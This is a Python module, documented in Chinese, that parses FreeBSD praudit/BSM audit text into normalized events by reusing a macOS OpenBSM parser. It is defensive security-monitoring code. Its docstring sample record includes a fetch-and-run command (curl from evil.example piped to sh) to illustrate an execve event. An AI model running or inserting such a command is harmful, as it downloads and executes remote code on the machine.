"""FreeBSD audit(4) / BSM 文本解析：``praudit`` 输出 → :class:`core.models.Event`。

设计要点（P5 / Tier 2）
=======================

FreeBSD 的 ``audit(4)`` 输出就是 **BSM token 文本**，与 macOS 的 OpenBSM
同源。因此本模块**不重复实现 token 语法**，而是复用
:mod:`adapters.macos.openbsm`（只读引用，不修改该模块）：

* header / token 行解析：``openbsm._parse_header_line``、``openbsm._parse_token_line``；
* 事件组装（argv 聚合、path、attribute、socket、event_type）：``openbsm._build_event``；
* socket 与时间戳工具：``openbsm.parse_socket``、``openbsm.parse_timestamp``。

本模块只补 **FreeBSD 与 macOS 的差异**（薄封装）：

1. **短 header 补齐**：FreeBSD 的 ``praudit`` 默认 header 只有 7 段
   （``header,长度,版本,事件名,修饰符,时间,毫秒``）+ 尾逗号；而 macOS 的
   ``praudit`` 会把 subject/return 内联进 17 段 header。本模块把 FreeBSD 短
   header **补齐到 14 段**再交给 macOS 解析器，保证同一套 token 语法只维护一份。
2. **``subject`` token**：FreeBSD 多行输出常把 pid/sid 放在独立的 ``subject`` 行
   （macOS 的 header 直接带 pid）。本模块按 OpenBSM ``audit_subject`` 的公开
   字段顺序尽力解析（:func:`parse_subject`）；header 已有值时以 header 为准。
3. **``return`` / ``trailer`` 边界**：``return,<状态>,<返回码>`` 补出
   ``target.status`` / ``target.retval``；``trailer`` 之后到下一个 ``header``
   之间的游离 token 一律丢弃，防止跨记录污染。
4. 产物标记 ``os='freebsd'``、``raw_source='bsm:<事件名>'``，与 macOS 的
   ``os='macos'`` / ``raw_source='openbsm:<事件名>'`` 区分；但**事件类型、
   命令行、路径、socket 解析结果与 macOS 解析器完全一致**（有测试断言）。

事件映射（与 macOS 侧共用同一判定逻辑）
=======================================

* ``execve(2)`` → ``process_create``（``argument`` 按下标聚合成命令行）；
* ``open(2)`` / ``openat(2)`` / ``creat(2)`` 等，且 flags 含 ``O_CREAT``(0x0200)
  或 ``O_TRUNC``(0x0400) → ``file_create``；纯读 open → ``other``；
* ``connect(2)`` → ``network_connect``；
* 其余 → ``other``。

参考样例（FreeBSD ``praudit`` 风格，自洽构造，非真实抓取）::

    header,208,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec,
    argument,0,0x00000000,sh
    argument,1,0x00000000,-c
    argument,2,0x00000000,curl -s http://evil.example/x.sh | sh
    path,/bin/sh
    attribute,100555,root,wheel,0,0,0,0
    subject,-1,root,wheel,root,wheel,1234,1000,0
    return,success,0
    trailer,208

不承诺（诚实标注，**未在 FreeBSD 真机验证**）
=============================================

* 本机是 Windows，解析逻辑只用**内置自洽样例**验证，未与真实 FreeBSD 日志核对；
* ``praudit -n`` 的数字事件名（如 ``23`` 代表 AUE_EXECVE）未映射，会归入 ``other``；
* open flags 只按 ``argument`` 文本识别；若某版本 ``praudit`` 改用
  ``file_flags`` token 打印 flags，需要后续适配；
* ``subject`` 字段顺序按 OpenBSM 公开格式实现，不同版本可能不同；解析失败时
  保持 ``pid=None``，不抛异常；
* 时区：``praudit`` 文本不含时区，统一按 UTC 标注（与 macOS 侧同一已知偏差）；
* 父进程（ppid）：BSM 文本不含 ppid，``parent`` 保持空值。
"""
from __future__ import annotations

from typing import Any, Dict, Iterable, List, Optional

from adapters.macos import openbsm
from adapters.macos.openbsm import AuditRecord
from core.models import Event

#: 实际承担 token 语法解析的上游模块（测试据此断言复用关系）
PARSER_SOURCE = 'adapters.macos.openbsm'

#: FreeBSD ``praudit`` 短 header 的固定段数：
#: ``header,记录长度,记录版本,事件名,事件修饰符,时间,毫秒``
FREEBSD_HEADER_FIELDS = 7

#: macOS 解析器要求 header 至少有 14 段（解析到 IP 字段为止）；
#: FreeBSD 短 header 需补齐到这个段数（见 ``openbsm._parse_header_line``）。
_MACOS_HEADER_MIN_FIELDS = 14

#: macOS 17 段 header 的“形态标记”：第 15 段是 ``text``、第 16 段是返回状态
_MACOS_TEXT_INDEX = 14
_MACOS_STATUS_INDEX = 15
_MACOS_STATUS_VALUES = frozenset({'success', 'failure'})

#: 部分 ``praudit`` 版本会在 ``subject`` 最前面打印字符标记（如 ``R``/``S``）
_SUBJECT_MARKERS = frozenset({'R', 'S', 'A'})

#: 直接复用 macOS 侧的两个纯函数（socket 解析 / 时间解析），不复制实现
parse_timestamp = openbsm.parse_timestamp
parse_socket = openbsm.parse_socket


# ---------------------------------------------------------------- 基础工具

def _opt_int(value: Any) -> Optional[int]:
    """宽松整数解析：失败返回 None（不抛异常）。"""
    if value is None or value == '':
        return None
    try:
        return int(str(value).strip(), 0)
    except (TypeError, ValueError):
        return None


# ---------------------------------------------------------------- header 归一化

def normalize_header_line(line: str) -> str:
    """把 FreeBSD ``praudit`` 短 header 补齐成 macOS 解析器可识别的 14 段形态。

    FreeBSD 默认输出（7 段 + 尾逗号）::

        header,208,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec,

    补齐后（第 8..14 段留空，交给 macOS 解析器按相同字段位置解释）::

        header,208,11,execve(2),0,Wed Nov  6 16:00:00 2026, + 123 msec,,,,,,,

    * 已经是 macOS 17 段形态（含内联 ``text,success,0``）的行**原样返回**；
    * ``praudit -l`` 单行记录：header 结束处（第一个已知 token 名）之后的
      token 会原样保留在补齐后的 header 后面，由 macOS 解析器切分；
    * 无法识别的畸形行原样返回，由上层跳过（不抛异常）。
    """
    text = (line or '').strip()
    if not text.startswith('header,'):
        return text
    fields = text.split(',')
    if len(fields) < 4:
        return text

    # ① macOS 17 段形态：原样交给 macOS 解析器
    if (len(fields) >= 16
            and fields[_MACOS_TEXT_INDEX].strip() == 'text'
            and fields[_MACOS_STATUS_INDEX].strip() in _MACOS_STATUS_VALUES):
        return text

    # ② 找 header 结束位置：第一个已知 token 名（praudit -l 单行形态）
    cut: Optional[int] = None
    for index in range(FREEBSD_HEADER_FIELDS, len(fields)):
        if fields[index].strip() in openbsm._KNOWN_TOKENS:
            cut = index
            break

    if cut is None:
        header_fields: List[str] = list(fields)
        remainder: List[str] = []
    else:
        header_fields = list(fields[:cut])
        remainder = list(fields[cut:])

    # 去掉尾逗号产生的空段
    while header_fields and not header_fields[-1].strip():
        header_fields.pop()

    if len(header_fields) < FREEBSD_HEADER_FIELDS:
        return text  # 段数不足，肯定是畸形行
    if len(header_fields) > _MACOS_HEADER_MIN_FIELDS:
        # 超过 14 段但又不是 macOS 17 段形态：不猜字段含义，原样交给上层
        return text

    header_fields += [''] * (_MACOS_HEADER_MIN_FIELDS - len(header_fields))
    return ','.join(header_fields + remainder)


# ---------------------------------------------------------------- token 语义

def _apply_return(record: AuditRecord, rest: str) -> None:
    """``return,<状态>,<返回码>`` → 补 ``record.status`` / ``record.retval``。

    header 已经带返回状态时（macOS 17 段形态）以 header 为准，不覆盖。
    """
    parts = [part.strip() for part in (rest or '').split(',')]
    status = parts[0] if parts else ''
    retval = parts[1] if len(parts) > 1 else ''
    if status and not record.status:
        record.status = status
    if retval and not record.retval:
        record.retval = retval


def parse_subject(rest: str) -> Dict[str, Any]:
    """尽力解析 FreeBSD ``subject`` token → ``{'pid','sid','user','group'}``。

    OpenBSM ``audit_subject`` 的公开字段顺序为::

        auid,euid,egid,ruid,rgid,pid,sid[,terminal,address]

    即 ``pid`` 落在下标 5。部分 ``praudit`` 版本会在最前面多打印一个字符
    标记（如 ``R``/``S``），本函数对 ``subject,R root,...`` 与
    ``subject,R,root,...`` 两种写法都做容错。

    解析失败返回空字典（不抛异常）；字段顺序**未与真实 FreeBSD 日志核对**，
    因此调用方只在 header 缺失时才采用（header 优先）。
    """
    raw = (rest or '').strip()
    if not raw:
        return {}
    parts = [part.strip() for part in raw.split(',')]
    # 形式一：subject,R root,root,...（标记与用户字段粘在一起）
    if parts and ' ' in parts[0]:
        head = parts[0].split()
        if len(head) > 1 and head[0] in _SUBJECT_MARKERS:
            parts[0] = ' '.join(head[1:])
    # 形式二：subject,R,root,root,...（标记独占一段）
    if parts and parts[0] in _SUBJECT_MARKERS:
        parts = parts[1:]
    if len(parts) < 6:
        return {}

    result: Dict[str, Any] = {}
    pid = _opt_int(parts[5])
    if pid is not None:
        result['pid'] = pid
    if len(parts) > 6:
        sid = _opt_int(parts[6])
        if sid is not None:
            result['sid'] = sid
    for key, index in (('user', 1), ('group', 2)):
        value = parts[index] if len(parts) > index else ''
        if value and value != '-1':
            result[key] = value
    return result


def _apply_subject(record: AuditRecord, rest: str) -> None:
    """把 ``subject`` token 解析出的 pid/sid/用户补进记录（header 优先）。"""
    info = parse_subject(rest)
    if record.pid is None and 'pid' in info:
        record.pid = info['pid']
    if record.sid is None and 'sid' in info:
        record.sid = info['sid']
    if not record.user and info.get('user'):
        record.user = info['user']
    if not record.group and info.get('group'):
        record.group = info['group']


def _absorb_inline(record: AuditRecord) -> None:
    """吸收 header 行内联 token 里的 ``subject`` / ``return`` 语义。

    ``praudit -l`` 单行记录时，token 与 header 在同一行，``openbsm`` 会把它们
    切开挂在 ``record.tokens`` 上；这里补上 FreeBSD 需要的状态/pid 提取。
    """
    for name, rest in record.tokens:
        if name == 'return':
            _apply_return(record, rest)
        elif name == 'subject':
            _apply_subject(record, rest)


# ---------------------------------------------------------------- 记录 / 事件

def parse_records(lines: Iterable[str]) -> List[AuditRecord]:
    """解析 ``praudit`` 文本为记录列表（FreeBSD 短 header + 逐行 token）。

    以 ``header`` 行开始、``trailer`` 行结束；缺 ``trailer`` 的最后一个记录
    也会保留（容错被截断的日志）。无法识别的行、未知 token 自动跳过。
    """
    records: List[AuditRecord] = []
    current: Optional[AuditRecord] = None

    def close() -> None:
        nonlocal current
        if current is not None:
            records.append(current)
            current = None

    for raw_line in lines or ():
        if not isinstance(raw_line, str):
            continue
        line = raw_line.strip()
        if not line or line.startswith('#'):
            continue
        if line.startswith('header,'):
            close()  # 上一条缺 trailer 也先收尾，避免 token 跨记录混入
            parsed = openbsm._parse_header_line(normalize_header_line(line))
            if parsed is None:
                continue
            current = parsed[0]
            _absorb_inline(current)
            trailer_index = next(
                (index for index, (name, _) in enumerate(current.tokens)
                 if name == 'trailer'), None)
            if trailer_index is not None:
                # 单行记录里 trailer 之后的内容不属于本记录
                del current.tokens[trailer_index + 1:]
                close()
            continue
        if current is None:
            continue  # header 之前 / trailer 之后的游离 token：丢弃
        token = openbsm._parse_token_line(line)
        if token is None:
            continue
        name, rest = token
        if name == 'return':
            _apply_return(current, rest)
        elif name == 'subject':
            _apply_subject(current, rest)
        current.tokens.append(token)
        if name == 'trailer':
            close()  # return/trailer 是记录结束边界
    close()
    return records


def build_event(record: AuditRecord, host: str = '') -> Event:
    """把一条 FreeBSD BSM 记录转成标准事件（复用 macOS 的事件组装逻辑）。

    唯一差异是平台标识：``os='freebsd'``、``raw_source='bsm:<事件名>'``。
    """
    event = openbsm._build_event(record, host=host)
    event.os = 'freebsd'
    event.raw_source = 'bsm:' + (record.event or 'UNKNOWN')
    return event


def parse_events(lines: Iterable[str], host: str = '') -> List[Event]:
    """解析多行 BSM 文本（逐行 token 或 ``praudit -l`` 单行两种形态）。"""
    return [build_event(record, host=host) for record in parse_records(lines)]


def parse_text(text: str, host: str = '') -> List[Event]:
    """解析整段 BSM/praudit 文本（等价于按行喂给 :func:`parse_events`）。"""
    return parse_events((text or '').splitlines(), host=host)
